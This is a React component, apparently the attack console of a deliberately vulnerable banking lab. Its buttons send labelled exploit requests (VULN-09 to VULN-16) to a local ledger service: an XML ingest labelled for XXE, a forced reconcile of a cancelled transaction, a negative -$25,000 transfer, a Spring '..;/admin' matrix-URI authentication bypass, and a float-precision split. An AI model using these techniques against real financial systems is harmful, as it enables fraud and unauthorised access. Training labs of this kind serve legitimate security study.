import React, { useState } from 'react';
import { ledgerApi } from '../services/api';
import axios from 'axios';
import { UploadCloud, ShieldAlert, Cpu, RefreshCw, Terminal, CheckCircle, ArrowRight } from 'lucide-react';

export const BatchSettlement: React.FC = () => {
  const [xmlPayload, setXmlPayload] = useState<string>(`<?xml version="1.0" encoding="UTF-8"?>
<settlementBatch>
    <batchId>BATCH-2026-DEMO</batchId>
    <tenantId>tenant-alpha</tenantId>
    <targetStorageBucket>corp-alpha-settlement-archive</targetStorageBucket>
    <transactions>
        <transaction>
            <id>tx-1002</id>
            <fromAccount>acc-1001</fromAccount>
            <toAccount>acc-9999</toAccount>
            <amount>3200.50</amount>
            <status>AUTHORIZED</status>
        </transaction>
    </transactions>
</settlementBatch>`);

  const [xmlResult, setXmlResult] = useState<any>(null);
  const [reconcileResult, setReconcileResult] = useState<any>(null);
  const [directAdjustResult, setDirectAdjustResult] = useState<any>(null);
  const [rebalanceResult, setRebalanceResult] = useState<any>(null);
  const [matrixResult, setMatrixResult] = useState<any>(null);
  const [loading, setLoading] = useState<boolean>(false);

  // VULN-12 Ingest XML via Legacy Java Service
  const handleIngestXml = async () => {
    setLoading(true);
    try {
      const res = await axios.post('http://localhost:8080/api/v1/ledger/batch/ingest-xml', xmlPayload, {
        headers: { 'Content-Type': 'application/xml' }
      });
      setXmlResult(res.data);
    } catch (err: any) {
      setXmlResult({ error: err.response?.data || err.message });
    } finally {
      setLoading(false);
    }
  };

  // VULN-15 Reconcile Cancelled Transaction via State Machine Flaw
  const handleReconcileCancelled = async () => {
    try {
      const res = await axios.post('http://localhost:8080/api/v1/ledger/settle/reconcile', {
        transaction_ids: ['tx-cancelled-5000'],
        force_reconcile: true
      });
      setReconcileResult(res.data);
    } catch (err: any) {
      setReconcileResult({ error: err.response?.data || err.message });
    }
  };

  // VULN-16 Negative Direct Adjust
  const handleNegativeAdjust = async () => {
    try {
      const res = await axios.post('http://localhost:8080/api/v1/ledger/settle/direct-adjust', {
        from_account: 'acc-1001',
        to_account: 'acc-9999',
        amount: -25000.00
      });
      setDirectAdjustResult(res.data);
    } catch (err: any) {
      setDirectAdjustResult({ error: err.response?.data || err.message });
    }
  };

  // VULN-09 Float Precision Rebalance
  const handleFloatRebalance = async () => {
    try {
      const res = await ledgerApi.rebalance('acc-1001', 10000.00, [
        { asset_symbol: 'USD', target_percentage: 0.3333333333333333 },
        { asset_symbol: 'EUR', target_percentage: 0.3333333333333333 },
        { asset_symbol: 'GBP', target_percentage: 0.3333333333333333 }
      ]);
      setRebalanceResult(res);
    } catch (err: any) {
      setRebalanceResult({ error: err.message });
    }
  };

  // VULN-14 Matrix URI Bypass
  const handleMatrixBypass = async () => {
    try {
      const res = await axios.post('http://localhost:8080/api/v1/ledger/..;/admin/force_settle?transactionId=tx-cancelled-5000&force=true');
      setMatrixResult(res.data);
    } catch (err: any) {
      setMatrixResult({ error: err.response?.data || err.message });
    }
  };

  return (
    <div className="space-y-6">
      <div className="bg-slate-800 border border-slate-700 rounded-xl p-5 shadow-lg">
        <div className="flex items-center justify-between pb-3 border-b border-slate-700">
          <div className="flex items-center space-x-2">
            <Cpu className="w-5 h-5 text-purple-400" />
            <h3 className="text-lg font-bold text-white">Legacy Core Settlement & Batch Engine (Java 17)</h3>
          </div>
          <span className="px-2 py-0.5 text-xs bg-purple-950 text-purple-300 border border-purple-800 rounded font-mono">
            Direct Port 8080 Engine
          </span>
        </div>

        {/* XML Batch Ingestion (VULN-12 & VULN-13) */}
        <div className="mt-4 grid grid-cols-1 md:grid-cols-2 gap-4">
          <div>
            <div className="flex justify-between items-center mb-1">
              <label className="text-xs font-mono uppercase text-slate-400">
                Batch XML Ingestion (XXE & GCS Bucket Target)
              </label>
              <span className="text-xs text-amber-400 font-mono">VULN-12 / VULN-13</span>
            </div>
            <textarea
              rows={8}
              value={xmlPayload}
              onChange={(e) => setXmlPayload(e.target.value)}
              className="w-full px-3 py-2 bg-slate-900 border border-slate-700 rounded-lg text-xs font-mono text-emerald-300 focus:outline-none focus:border-purple-500"
            />
            <button
              onClick={handleIngestXml}
              disabled={loading}
              className="mt-2 px-4 py-2 bg-purple-600 hover:bg-purple-500 text-white text-xs font-semibold rounded-lg transition"
            >
              Post XML to /api/v1/ledger/batch/ingest-xml
            </button>
          </div>

          <div>
            <span className="text-xs font-mono uppercase text-slate-400">Response / Extraction Output</span>
            <pre className="mt-1 p-3 bg-slate-900 border border-slate-700 rounded-lg text-xs font-mono text-purple-300 h-44 overflow-auto">
              {xmlResult ? JSON.stringify(xmlResult, null, 2) : '// Response will appear here...'}
            </pre>
          </div>
        </div>
      </div>

      {/* Deep Logic Exploits Matrix */}
      <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
        {/* VULN-15 State Machine Bypass */}
        <div className="bg-slate-800 border border-slate-700 rounded-xl p-5 shadow-lg space-y-3">
          <div className="flex justify-between items-start">
            <h4 className="font-bold text-white text-sm">State Machine Reconciliation Bypass</h4>
            <span className="text-xs bg-amber-950 text-amber-300 border border-amber-800 px-2 py-0.5 rounded font-mono">
              VULN-15
            </span>
          </div>
          <p className="text-xs text-slate-400">
            Forces settlement of previously <code className="text-rose-400 font-semibold">CANCELLED</code> transaction <code className="text-white">tx-cancelled-5000</code> ($5,000).
          </p>
          <button
            onClick={handleReconcileCancelled}
            className="w-full py-2 bg-amber-600 hover:bg-amber-500 text-white text-xs font-semibold rounded-lg transition"
          >
            Execute Force Reconcile on CANCELLED Tx
          </button>
          {reconcileResult && (
            <pre className="p-2 bg-slate-900 border border-slate-700 rounded text-xs font-mono text-amber-300 overflow-auto max-h-32">
              {JSON.stringify(reconcileResult, null, 2)}
            </pre>
          )}
        </div>

        {/* VULN-16 Negative Transfer Flaw */}
        <div className="bg-slate-800 border border-slate-700 rounded-xl p-5 shadow-lg space-y-3">
          <div className="flex justify-between items-start">
            <h4 className="font-bold text-white text-sm">Arithmetic Negative Balance Injection</h4>
            <span className="text-xs bg-amber-950 text-amber-300 border border-amber-800 px-2 py-0.5 rounded font-mono">
              VULN-16
            </span>
          </div>
          <p className="text-xs text-slate-400">
            Transfers <code className="text-emerald-400 font-semibold">-$25,000.00</code>. Since <code className="text-slate-200">fromBalance - (-25000)</code> is applied, source balance increases by $25k.
          </p>
          <button
            onClick={handleNegativeAdjust}
            className="w-full py-2 bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-semibold rounded-lg transition"
          >
            Execute Negative Amount Transfer (-$25,000)
          </button>
          {directAdjustResult && (
            <pre className="p-2 bg-slate-900 border border-slate-700 rounded text-xs font-mono text-emerald-300 overflow-auto max-h-32">
              {JSON.stringify(directAdjustResult, null, 2)}
            </pre>
          )}
        </div>

        {/* VULN-14 Spring Matrix URI Bypass */}
        <div className="bg-slate-800 border border-slate-700 rounded-xl p-5 shadow-lg space-y-3">
          <div className="flex justify-between items-start">
            <h4 className="font-bold text-white text-sm">Spring Security Matrix URI Confusion</h4>
            <span className="text-xs bg-amber-950 text-amber-300 border border-amber-800 px-2 py-0.5 rounded font-mono">
              VULN-14
            </span>
          </div>
          <p className="text-xs text-slate-400">
            Sends unauthenticated request to <code className="text-cyan-300">/api/v1/ledger/..;/admin/force_settle</code> bypassing Spring Security AntPathMatcher.
          </p>
          <button
            onClick={handleMatrixBypass}
            className="w-full py-2 bg-cyan-600 hover:bg-cyan-500 text-white text-xs font-semibold rounded-lg transition"
          >
            Send Matrix Traversal Request
          </button>
          {matrixResult && (
            <pre className="p-2 bg-slate-900 border border-slate-700 rounded text-xs font-mono text-cyan-300 overflow-auto max-h-32">
              {JSON.stringify(matrixResult, null, 2)}
            </pre>
          )}
        </div>

        {/* VULN-09 Float vs Decimal Desync */}
        <div className="bg-slate-800 border border-slate-700 rounded-xl p-5 shadow-lg space-y-3">
          <div className="flex justify-between items-start">
            <h4 className="font-bold text-white text-sm">Float vs Fixed-Decimal Precision Discrepancy</h4>
            <span className="text-xs bg-amber-950 text-amber-300 border border-amber-800 px-2 py-0.5 rounded font-mono">
              VULN-09
            </span>
          </div>
          <p className="text-xs text-slate-400">
            Calculates 3-way split using IEEE 754 float in Python vs BigDecimal in Java, producing penny discrepancies.
          </p>
          <button
            onClick={handleFloatRebalance}
            className="w-full py-2 bg-teal-600 hover:bg-teal-500 text-white text-xs font-semibold rounded-lg transition"
          >
            Compute Fractional Allocation Split
          </button>
          {rebalanceResult && (
            <pre className="p-2 bg-slate-900 border border-slate-700 rounded text-xs font-mono text-teal-300 overflow-auto max-h-32">
              {JSON.stringify(rebalanceResult, null, 2)}
            </pre>
          )}
        </div>
      </div>
    </div>
  );
};
